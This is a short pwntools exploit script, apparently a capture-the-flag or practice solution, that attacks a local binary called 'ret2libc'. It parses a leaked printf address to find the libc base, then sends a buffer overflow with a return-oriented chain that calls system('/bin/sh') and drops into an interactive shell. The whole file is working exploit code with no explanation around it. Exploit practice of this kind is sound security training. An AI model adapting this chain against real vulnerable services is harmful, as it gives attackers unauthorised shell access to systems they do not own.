from pwn import *

p = process("./ret2libc")

libc = ELF("libc6_2.35-0ubuntu3.8_amd64.so")
rop = ROP("libc6_2.35-0ubuntu3.8_amd64.so")

p.recvuntil(b"0x")
printf_addr = int(p.recvline(), 16)
libc.address = printf_addr - libc.symbols['printf']


payload = b'A' * 16
pop_rdi = libc.address + rop.find_gadget(["pop rdi", "ret"]).address
payload += p64(pop_rdi)
payload += p64(next(libc.search(b"/bin/sh")))
payload += p64(libc.address + rop.find_gadget(["ret"]).address)
payload += p64(libc.symbols["system"])

p.sendline(payload)
p.interactive()